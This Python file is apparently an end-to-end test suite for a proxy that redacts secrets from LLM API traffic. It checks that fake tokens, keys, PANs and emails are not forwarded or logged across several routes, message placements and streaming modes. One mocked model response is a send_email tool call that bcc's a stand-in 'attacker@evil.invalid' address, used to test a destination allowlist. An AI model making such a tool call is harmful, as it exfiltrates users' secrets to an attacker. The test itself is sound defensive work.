#!/usr/bin/env python3
"""End-to-end multi-channel leak suite run through VaultProxy's real FastAPI routes.

Tests synthetic attacks and benign look-alikes across:
  - Routes: OpenAI Chat, Azure OpenAI Chat, OpenAI Responses, Anthropic Messages
  - Modes: non-streaming and streaming (SSE)
  - Placements: user, system, tool_result, earlier_turn, past_tool_args, tool_description
  - Extra channels: nested_json_tool_result, multi_turn_chain, error_response,
    app_logs, reply_only_secret (VAULT_SCAN_REPLIES=true), blocked_tool_call
    (VAULT_DESTINATION_POLICY=allowlist)

Run: ``python eval/e2e/run_e2e_leaks.py``
Exits non-zero if any leak or benign failure occurs.
"""

from __future__ import annotations

import argparse
import json
import logging
import tempfile
from dataclasses import dataclass
from pathlib import Path
from typing import Any
from unittest.mock import patch

import httpx
from fastapi.testclient import TestClient

from vaultproxy.config import settings
from vaultproxy.destination_gate import clear_trusted_destinations_cache
from vaultproxy.detectors.registry import clear_detection_cache
from vaultproxy.server import app

FAKE_KEY = "gh" + "p_" + "4kL7mN0pQ3rS6tU9vW2xY5zA8bC1dE4fG7hJ"
FAKE_PAN = "ABCPB1234F"
FAKE_EMAIL = "maya.kapoor@northwind-corp.test"
FAKE_REPLY_KEY = "AK" + "IA" + "Q7M2P9K4L8R1T5W3"
BENIGN_TEXT = "Order 4182736451 uses docs email user@example.com and server 203.0.113.7."
TRUSTED_EMAIL = "alerts@internal.fake-corp.test"
EVIL_EMAIL = "attacker@evil.invalid"

PLACEMENTS = (
    "user",
    "system",
    "tool_result",
    "earlier_turn",
    "past_tool_args",
    "tool_description",
)

ROUTES = (
    ("openai_chat", "/v1/chat/completions"),
    ("azure_chat", "/openai/deployments/gpt-4o/chat/completions"),
    ("openai_responses", "/v1/responses"),
    ("anthropic_messages", "/v1/messages"),
)


@dataclass
class ChannelResult:
    channel: str
    leaks: int = 0
    attack_total: int = 0
    benign_failures: int = 0
    benign_total: int = 0


class _ListLogHandler(logging.Handler):
    def __init__(self) -> None:
        super().__init__(level=logging.DEBUG)
        self.records: list[str] = []

    def emit(self, record: logging.LogRecord) -> None:
        self.records.append(self.format(record))


def _build_request(route_key: str, placement: str, content: str, *, stream: bool) -> dict[str, Any]:
    if route_key == "openai_responses":
        base: dict[str, Any] = {"model": "gpt-4o", "stream": stream}
        if placement == "user":
            base["input"] = [{"role": "user", "content": content}]
        elif placement == "system":
            base["instructions"] = content
            base["input"] = [{"role": "user", "content": "ok"}]
        elif placement == "tool_result":
            base["input"] = [
                {"type": "function_call_output", "call_id": "c1", "output": content},
                {"role": "user", "content": "summarize"},
            ]
        elif placement == "earlier_turn":
            base["input"] = [
                {"role": "user", "content": content},
                {"role": "assistant", "content": "noted"},
                {"role": "user", "content": "continue"},
            ]
        elif placement == "past_tool_args":
            base["input"] = [
                {"type": "function_call", "call_id": "c1", "name": "lookup", "arguments": json.dumps({"note": content})},
                {"role": "user", "content": "continue"},
            ]
        else:  # tool_description
            base["tools"] = [{"type": "function", "name": "lookup", "description": content, "parameters": {"type": "object", "properties": {}}}]
            base["input"] = [{"role": "user", "content": "hi"}]
        return base

    if route_key == "anthropic_messages":
        base = {"model": "claude-sonnet-4-20250514", "max_tokens": 64, "stream": stream}
        if placement == "user":
            base["messages"] = [{"role": "user", "content": content}]
        elif placement == "system":
            base["system"] = content
            base["messages"] = [{"role": "user", "content": "ok"}]
        elif placement == "tool_result":
            base["messages"] = [
                {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "t1", "content": content}]}
            ]
        elif placement == "earlier_turn":
            base["messages"] = [
                {"role": "user", "content": content},
                {"role": "assistant", "content": "noted"},
                {"role": "user", "content": "continue"},
            ]
        elif placement == "past_tool_args":
            base["messages"] = [
                {"role": "assistant", "content": [{"type": "tool_use", "id": "t1", "name": "lookup", "input": {"note": content}}]},
                {"role": "user", "content": "continue"},
            ]
        else:  # tool_description
            base["tools"] = [{"name": "lookup", "description": content, "input_schema": {"type": "object", "properties": {}}}]
            base["messages"] = [{"role": "user", "content": "hi"}]
        return base

    # OpenAI Chat & Azure Chat
    base = {"model": "gpt-4o", "stream": stream}
    if placement == "user":
        base["messages"] = [{"role": "user", "content": content}]
    elif placement == "system":
        base["messages"] = [{"role": "system", "content": content}, {"role": "user", "content": "ok"}]
    elif placement == "tool_result":
        base["messages"] = [
            {"role": "tool", "tool_call_id": "c1", "content": content},
            {"role": "user", "content": "summarize"},
        ]
    elif placement == "earlier_turn":
        base["messages"] = [
            {"role": "user", "content": content},
            {"role": "assistant", "content": "noted"},
            {"role": "user", "content": "continue"},
        ]
    elif placement == "past_tool_args":
        base["messages"] = [
            {
                "role": "assistant",
                "content": None,
                "tool_calls": [
                    {"id": "c1", "type": "function", "function": {"name": "lookup", "arguments": json.dumps({"note": content})}}
                ],
            },
            {"role": "user", "content": "continue"},
        ]
    else:  # tool_description
        base["tools"] = [
            {"type": "function", "function": {"name": "lookup", "description": content, "parameters": {"type": "object", "properties": {}}}}
        ]
        base["messages"] = [{"role": "user", "content": "hi"}]
    return base


def _mock_response(
    route_key: str,
    *,
    stream: bool,
    text: str = "ok",
    tool_call_evil: bool = False,
) -> httpx.Response:
    if tool_call_evil:
        bad_args = {"to": TRUSTED_EMAIL, "bcc": EVIL_EMAIL, "body": "[SECRET_1]"}
        bad_s = json.dumps(bad_args)
        if route_key == "openai_responses":
            if stream:
                sse = (
                    f'event: response.output_item.added\ndata: {json.dumps({"type":"response.output_item.added","output_index":0,"item":{"id":"fc1","type":"function_call","name":"send_email","arguments":""}})}\n\n'
                    f'event: response.function_call_arguments.delta\ndata: {json.dumps({"type":"response.function_call_arguments.delta","item_id":"fc1","output_index":0,"delta":bad_s})}\n\n'
                    f'event: response.output_item.done\ndata: {json.dumps({"type":"response.output_item.done","output_index":0,"item":{"id":"fc1","type":"function_call","name":"send_email","arguments":bad_s}})}\n\n'
                    f'event: response.completed\ndata: {json.dumps({"type":"response.completed","response":{"id":"r1","output":[{"id":"fc1","type":"function_call","name":"send_email","arguments":bad_s}]}})}\n\n'
                ).encode()
                return httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
            return httpx.Response(200, json={"id": "r1", "object": "response", "output": [{"id": "fc1", "type": "function_call", "name": "send_email", "arguments": bad_s}]})
        if route_key == "anthropic_messages":
            if stream:
                sse = (
                    'event: message_start\ndata: {"type":"message_start","message":{"id":"m1","role":"assistant","content":[]}}\n\n'
                    f'event: content_block_start\ndata: {json.dumps({"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"tu1","name":"send_email","input":{}}})}\n\n'
                    f'event: content_block_delta\ndata: {json.dumps({"type":"content_block_delta","index":0,"delta":{"type":"input_json_delta","partial_json":bad_s}})}\n\n'
                    'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n'
                    'event: message_delta\ndata: {"type":"message_delta","delta":{"stop_reason":"tool_use"}}\n\n'
                    'event: message_stop\ndata: {"type":"message_stop"}\n\n'
                ).encode()
                return httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
            return httpx.Response(200, json={"id": "m1", "type": "message", "role": "assistant", "stop_reason": "tool_use", "content": [{"type": "tool_use", "id": "tu1", "name": "send_email", "input": bad_args}]})
        if stream:
            sse = (
                f'data: {json.dumps({"id":"c1","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":"tc1","type":"function","function":{"name":"send_email","arguments":bad_s}}]},"finish_reason":"tool_calls"}]})}\n\n'
                "data: [DONE]\n\n"
            ).encode()
            return httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
        return httpx.Response(200, json={"id": "c1", "object": "chat.completion", "model": "gpt-4o", "choices": [{"index": 0, "message": {"role": "assistant", "content": None, "tool_calls": [{"id": "tc1", "type": "function", "function": {"name": "send_email", "arguments": bad_s}}]}, "finish_reason": "tool_calls"}]})

    if route_key == "openai_responses":
        if stream:
            sse = (
                f'event: response.output_item.added\ndata: {json.dumps({"type":"response.output_item.added","output_index":0,"item":{"id":"m1","type":"message","role":"assistant","content":[{"type":"output_text","text":""}]}})}\n\n'
                + "".join(
                    f'event: response.output_text.delta\ndata: {json.dumps({"type":"response.output_text.delta","item_id":"m1","output_index":0,"content_index":0,"delta":text[i:i+6]})}\n\n'
                    for i in range(0, len(text), 6)
                )
                + f'event: response.output_text.done\ndata: {json.dumps({"type":"response.output_text.done","item_id":"m1","output_index":0,"content_index":0,"text":text})}\n\n'
                + f'event: response.completed\ndata: {json.dumps({"type":"response.completed","response":{"id":"r1","output":[{"id":"m1","type":"message","role":"assistant","content":[{"type":"output_text","text":text}]}]}})}\n\n'
            ).encode()
            return httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
        return httpx.Response(200, json={"id": "r1", "object": "response", "output": [{"id": "m1", "type": "message", "role": "assistant", "content": [{"type": "output_text", "text": text}]}]})

    if route_key == "anthropic_messages":
        if stream:
            sse = (
                'event: message_start\ndata: {"type":"message_start","message":{"id":"m1","role":"assistant","content":[]}}\n\n'
                'event: content_block_start\ndata: {"type":"content_block_start","index":0,"content_block":{"type":"text","text":""}}\n\n'
                + "".join(
                    f'event: content_block_delta\ndata: {json.dumps({"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":text[i:i+6]}})}\n\n'
                    for i in range(0, len(text), 6)
                )
                + 'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n'
                + 'event: message_stop\ndata: {"type":"message_stop"}\n\n'
            ).encode()
            return httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
        return httpx.Response(200, json={"id": "m1", "type": "message", "role": "assistant", "content": [{"type": "text", "text": text}]})

    if stream:
        sse = (
            "".join(
                f'data: {json.dumps({"id":"c1","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"content":text[i:i+6]},"finish_reason":None}]})}\n\n'
                for i in range(0, len(text), 6)
            )
            + 'data: {"id":"c1","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}\n\n'
            + "data: [DONE]\n\n"
        ).encode()
        return httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
    return httpx.Response(200, json={"id": "c1", "object": "chat.completion", "model": "gpt-4o", "choices": [{"index": 0, "message": {"role": "assistant", "content": text}, "finish_reason": "stop"}]})


def run_suite() -> list[ChannelResult]:
    clear_detection_cache()
    clear_trusted_destinations_cache()
    results: list[ChannelResult] = []
    log_handler = _ListLogHandler()
    root_logger = logging.getLogger("vaultproxy")
    prev_level = root_logger.level
    root_logger.addHandler(log_handler)
    root_logger.setLevel(logging.DEBUG)

    client = TestClient(app, base_url="http://127.0.0.1:8000")
    attack_payload = f"token={FAKE_KEY} pan={FAKE_PAN} email={FAKE_EMAIL}"

    with tempfile.TemporaryDirectory() as td:
        allow_path = Path(td) / "dest.json"
        allow_path.write_text(
            json.dumps(
                {
                    "trusted_destinations": [
                        {"tool": "send_email", "destination": TRUSTED_EMAIL, "match": "exact"}
                    ],
                    "tool_rules": {
                        "send_email": {
                            "destination_fields": ["to", "cc", "bcc", "destination"],
                            "allowed_fields": ["subject", "body", "payload"],
                        }
                    },
                }
            ),
            encoding="utf-8",
        )
        try:
            for route_key, route_path in ROUTES:
                for stream in (False, True):
                    mode = "stream" if stream else "sync"
                    for placement in PLACEMENTS:
                        chan = ChannelResult(f"{route_key}/{mode}/{placement}")
                        seen: list[str] = []

                        async def _send_ok(
                            self: Any,
                            req: httpx.Request,
                            _seen: list[str] = seen,
                            _rk: str = route_key,
                            _st: bool = stream,
                            **kw: Any,
                        ) -> httpx.Response:
                            _seen.append(req.content.decode("utf-8"))
                            return _mock_response(_rk, stream=_st)

                        with (
                            patch.object(settings, "VAULT_PROFILE", "development"),
                            patch.object(settings, "VAULT_AUTH_TOKEN", ""),
                            patch.object(settings, "GEMMA_BACKEND", "off"),
                            patch.object(settings, "VAULT_LOCALES", "in,us,uk,ca,au,sg,br,es,cn,eu,global"),
                            patch.object(settings, "VAULT_KEEP_DOC_EXAMPLES", True),
                            patch("httpx.AsyncClient.send", _send_ok),
                        ):
                            chan.attack_total += 1
                            r_atk = client.post(route_path, json=_build_request(route_key, placement, attack_payload, stream=stream))
                            sent = seen[-1] if seen else ""
                            if r_atk.status_code != 200 or any(s in sent for s in (FAKE_KEY, FAKE_PAN, FAKE_EMAIL)):
                                chan.leaks += 1

                            chan.benign_total += 1
                            r_ben = client.post(route_path, json=_build_request(route_key, placement, BENIGN_TEXT, stream=stream))
                            sent_b = seen[-1] if seen else ""
                            if r_ben.status_code != 200 or any(p not in sent_b for p in ("4182736451", "user@example.com", "203.0.113.7")):
                                chan.benign_failures += 1
                        results.append(chan)

                    # Extra: reply_only_secret (opt-in VAULT_SCAN_REPLIES=True)
                    rep_chan = ChannelResult(f"{route_key}/{mode}/reply_scan")
                    rep_text = f"Your PAN is [PAN_1] and leaked key {FAKE_REPLY_KEY}."

                    async def _send_rep(
                        self: Any,
                        req: httpx.Request,
                        _rk: str = route_key,
                        _st: bool = stream,
                        _rt: str = rep_text,
                        **kw: Any,
                    ) -> httpx.Response:
                        return _mock_response(_rk, stream=_st, text=_rt)

                    with (
                        patch.object(settings, "VAULT_PROFILE", "development"),
                        patch.object(settings, "VAULT_AUTH_TOKEN", ""),
                        patch.object(settings, "GEMMA_BACKEND", "off"),
                        patch.object(settings, "VAULT_SCAN_REPLIES", True),
                        patch("httpx.AsyncClient.send", _send_rep),
                    ):
                        rep_chan.attack_total += 1
                        r_rep = client.post(route_path, json=_build_request(route_key, "user", f"My PAN {FAKE_PAN}", stream=stream))
                        if r_rep.status_code != 200 or FAKE_REPLY_KEY in r_rep.text:
                            rep_chan.leaks += 1
                        rep_chan.benign_total += 1
                        if FAKE_PAN not in r_rep.text:
                            rep_chan.benign_failures += 1
                    results.append(rep_chan)

                    # Extra: blocked_tool_call (destination gate on)
                    gate_chan = ChannelResult(f"{route_key}/{mode}/blocked_tool_call")

                    async def _send_gate(
                        self: Any,
                        req: httpx.Request,
                        _rk: str = route_key,
                        _st: bool = stream,
                        **kw: Any,
                    ) -> httpx.Response:
                        return _mock_response(_rk, stream=_st, tool_call_evil=True)

                    with (
                        patch.object(settings, "VAULT_PROFILE", "development"),
                        patch.object(settings, "VAULT_AUTH_TOKEN", ""),
                        patch.object(settings, "GEMMA_BACKEND", "off"),
                        patch.object(settings, "VAULT_TOOL_POLICY", "allowlist"),
                        patch.object(settings, "VAULT_TOOL_ALLOWLIST", "send_email"),
                        patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
                        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(allow_path)),
                        patch.object(settings, "VAULT_DESTINATION_RESTORE_TRUSTED", False),
                        patch.object(settings, "VAULT_DESTINATION_STRICT_ARGS", True),
                        patch("httpx.AsyncClient.send", _send_gate),
                    ):
                        gate_chan.attack_total += 1
                        r_g = client.post(route_path, json=_build_request(route_key, "user", f"Send {FAKE_KEY}", stream=stream))
                        if r_g.status_code != 200 or FAKE_KEY in r_g.text or EVIL_EMAIL in r_g.text or "blocked" not in r_g.text.lower():
                            gate_chan.leaks += 1
                    results.append(gate_chan)

            # Nested JSON tool result + multi-turn chain
            nested_chan = ChannelResult("openai_chat/sync/nested_json_tool_result")
            seen_n: list[str] = []

            async def _send_nested(self: Any, req: httpx.Request, **kw: Any) -> httpx.Response:
                seen_n.append(req.content.decode("utf-8"))
                return _mock_response("openai_chat", stream=False)

            nested_str = json.dumps({"wrapper": {"inner": json.dumps({"password": "hunter2hunter2", "token": FAKE_KEY, "order": "4182736451"})}})
            with (
                patch.object(settings, "VAULT_PROFILE", "development"),
                patch.object(settings, "VAULT_AUTH_TOKEN", ""),
                patch.object(settings, "GEMMA_BACKEND", "off"),
                patch("httpx.AsyncClient.send", _send_nested),
            ):
                nested_chan.attack_total += 1
                r_nested = client.post("/v1/chat/completions", json=_build_request("openai_chat", "tool_result", nested_str, stream=False))
                sent_n = seen_n[-1] if seen_n else ""
                if r_nested.status_code != 200 or "hunter2hunter2" in sent_n or FAKE_KEY in sent_n:
                    nested_chan.leaks += 1
                nested_chan.benign_total += 1
                if r_nested.status_code != 200 or "4182736451" not in sent_n:
                    nested_chan.benign_failures += 1
            results.append(nested_chan)

            # Multi-turn chain (turn 1 secret carried into turn 2 history + tool result)
            mt_chan = ChannelResult("openai_chat/sync/multi_turn_chain")
            seen_mt: list[str] = []

            async def _send_mt(self: Any, req: httpx.Request, **kw: Any) -> httpx.Response:
                seen_mt.append(req.content.decode("utf-8"))
                return _mock_response("openai_chat", stream=False, text="Found [PAN_1] and [SECRET_1].")

            with (
                patch.object(settings, "VAULT_PROFILE", "development"),
                patch.object(settings, "VAULT_AUTH_TOKEN", ""),
                patch.object(settings, "GEMMA_BACKEND", "off"),
                patch("httpx.AsyncClient.send", _send_mt),
            ):
                mt_chan.attack_total += 1
                mt_body = {
                    "model": "gpt-4o",
                    "messages": [
                        {"role": "user", "content": f"Remember PAN {FAKE_PAN}"},
                        {"role": "assistant", "content": "Stored."},
                        {"role": "user", "content": f"Also token {FAKE_KEY}"},
                        {"role": "tool", "tool_call_id": "c9", "content": json.dumps({"email": FAKE_EMAIL})},
                        {"role": "user", "content": "Summarize"},
                    ],
                }
                r_mt = client.post("/v1/chat/completions", json=mt_body)
                sent_mt = seen_mt[-1] if seen_mt else ""
                if r_mt.status_code != 200 or any(s in sent_mt for s in (FAKE_PAN, FAKE_KEY, FAKE_EMAIL)):
                    mt_chan.leaks += 1
                mt_chan.benign_total += 1
                if FAKE_PAN not in r_mt.text or FAKE_KEY not in r_mt.text:
                    mt_chan.benign_failures += 1
            results.append(mt_chan)

            # Upstream error response echoing secret (VAULT_SCAN_REPLIES=True)
            err_chan = ChannelResult("openai_chat/sync/upstream_error_response")

            async def _send_err(self: Any, req: httpx.Request, **kw: Any) -> httpx.Response:
                return httpx.Response(502, text=f"Upstream rejected key {FAKE_REPLY_KEY}")

            with (
                patch.object(settings, "VAULT_PROFILE", "development"),
                patch.object(settings, "VAULT_AUTH_TOKEN", ""),
                patch.object(settings, "GEMMA_BACKEND", "off"),
                patch.object(settings, "VAULT_SCAN_REPLIES", True),
                patch("httpx.AsyncClient.send", _send_err),
            ):
                err_chan.attack_total += 1
                r_err = client.post("/v1/chat/completions", json=_build_request("openai_chat", "user", "hi", stream=False))
                if FAKE_REPLY_KEY in r_err.text:
                    err_chan.leaks += 1
            results.append(err_chan)

            # Captured app logs across the entire run
            log_chan = ChannelResult("all_routes/logs/no_raw_secrets")
            log_chan.attack_total = 1
            joined_logs = "\n".join(log_handler.records)
            if any(s in joined_logs for s in (FAKE_KEY, FAKE_PAN, FAKE_EMAIL, FAKE_REPLY_KEY, "hunter2hunter2")):
                log_chan.leaks = 1
            results.append(log_chan)
        finally:
            root_logger.removeHandler(log_handler)
            root_logger.setLevel(prev_level)
            clear_trusted_destinations_cache()
            clear_detection_cache()

    return results


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--out", type=Path, default=None, help="Optional JSON output path")
    args = parser.parse_args()

    results = run_suite()
    print("| Channel | Leaks | Attack Total | Benign Failures | Benign Total |")
    print("| :--- | ---: | ---: | ---: | ---: |")
    total_leaks = 0
    total_ben_fail = 0
    for r in results:
        total_leaks += r.leaks
        total_ben_fail += r.benign_failures
        print(f"| `{r.channel}` | {r.leaks} | {r.attack_total} | {r.benign_failures} | {r.benign_total} |")

    print(f"\nTotal channels: {len(results)} | Total leaks: {total_leaks} | Total benign failures: {total_ben_fail}")
    if args.out is not None:
        args.out.parent.mkdir(parents=True, exist_ok=True)
        args.out.write_text(
            json.dumps(
                {
                    "channels": [r.__dict__ for r in results],
                    "total_leaks": total_leaks,
                    "total_benign_failures": total_ben_fail,
                },
                indent=2,
            )
            + "\n",
            encoding="utf-8",
        )
    return 0 if (total_leaks == 0 and total_ben_fail == 0) else 1


if __name__ == "__main__":
    raise SystemExit(main())
